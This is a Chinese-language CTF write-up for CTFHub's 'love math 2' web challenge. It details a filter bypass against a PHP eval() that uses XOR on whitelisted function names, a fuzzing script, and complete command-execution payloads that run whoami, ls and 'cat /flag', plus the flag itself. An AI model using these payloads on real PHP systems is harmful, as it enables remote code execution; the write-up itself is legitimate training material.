---
layout: null
---

### 题目名称：love math 2

题目来源：CTFHub（原题：NestCTF-2019-Web-love math 2）

题目类别：Web

题目描述：

![love math 2 首页源码](Ch-ph-wp35-1.jpg)

![白名单部分](Ch-ph-wp35-2.jpg)

### 解题思路

入口是 eval('echo '.$content.';')，要执行命令就得让 $content 拼出能调 system 的代码。直接写 system 撞白名单，用引号撞黑名单，所以思路是先拿到 $_GET，再用变量函数去调。

$_GET 本身不能出现，但 $pi 这个变量名是白名单里的 pi，合法。中括号被禁，{} 没禁，$_GET{1} 和 $_GET[1] 等价。

这题的白名单里没有 base_convert 和 dechex，进制转换只剩 decbin、decoct、hexdec 这些只产数字的函数，拼不出字母。真正的出口是位运算：PHP 里字符串和数字做 ^ 时，数字先转成字符串再逐字符异或，所以「白名单函数名 ^ 两位数字」能造出任意字符。

mt_rand ^ 23：m(0x6d) ^ 2(0x32) = 0x5f 是下划线，t(0x74) ^ 3(0x33) = 0x47 是 G，合起来是 _G。tan ^ 15 同理得到 ET。

$pi=$$pi 让 $pi 变成 $_GET，$pi{1}($pi{2}) 就是 $_GET{1}($_GET{2})。

### 详细步骤

1. 不传 c 参数打开页面，源码直接给出来，确认三个限制：长度小于 60、黑名单字符、函数白名单

2. 确认 base_convert 和 dechex 都被删了，用不了那套进制转换

    ```
    ?c=base_convert(1,10,36)   →  请不要输入奇奇怪怪的函数
    ?c=dechex(1)               →  请不要输入奇奇怪怪的函数
    ?c=hexdec(1)               →  1
    ```

3. 思路转向位运算：字符串和数字做 ^ 时，数字会被当成字符串逐字符异或，所以可以用白名单函数名当左边，数字当右边，造出任意字符

4. 用 fuzz 找能拼出 _GET 的组合

    ```php
    $payload = ['abs','acos',...,'mt_rand','tan','tanh'];
    for($k=1;$k<=sizeof($payload);$k++){
        for($i=0;$i<9;$i++){
            for($j=0;$j<=9;$j++){
                $exp = $payload[$k] ^ $i.$j;
                echo($payload[$k]."^$i$j"."==>$exp");
            }
        }
    }
    ```

    找到两组：

    ```
    mt_rand^23  =>  _G
    tan^15      =>  ET
    ```

5. 拼出 $_GET

    ```
    $pi=(mt_rand^(2).(3)).(tan^(1).(5));
    ```

    (2).(3) 是把 2 和 3 用点拼成字符串 "23"，所以 mt_rand^23 等价于 mt_rand 和 "23" 异或

6. 让 $pi 变成 $_GET，再当变量函数用

    ```
    $pi=$$pi;$pi{1}($pi{2})
    ```

    即 $_GET{1}($_GET{2})

7. 传参执行命令

    ```
    ?c=$pi=(mt_rand^(2).(3)).(tan^(1).(5));$pi=$$pi;$pi{1}($pi{2})&1=system&2=whoami
    ```

    返回 _GETwww-data，命令执行成功

8. 先看根目录

    ```
    ?c=$pi=(mt_rand^(2).(3)).(tan^(1).(5));$pi=$$pi;$pi{1}($pi{2})&1=system&2=ls /
    ```

    根目录下有个 flag 文件

9. 读 flag

    ```
    ?c=$pi=(mt_rand^(2).(3)).(tan^(1).(5));$pi=$$pi;$pi{1}($pi{2})&1=system&2=cat /flag
    ```

    返回 ctfhub{1299dc9e151ad5abae2c48d6}，获得flag

### Payload

```
?c=$pi=(mt_rand^(2).(3)).(tan^(1).(5));$pi=$$pi;$pi{1}($pi{2})&1=system&2=cat /flag
```

### flag

ctfhub{1299dc9e151ad5abae2c48d6}

### 总结&反思
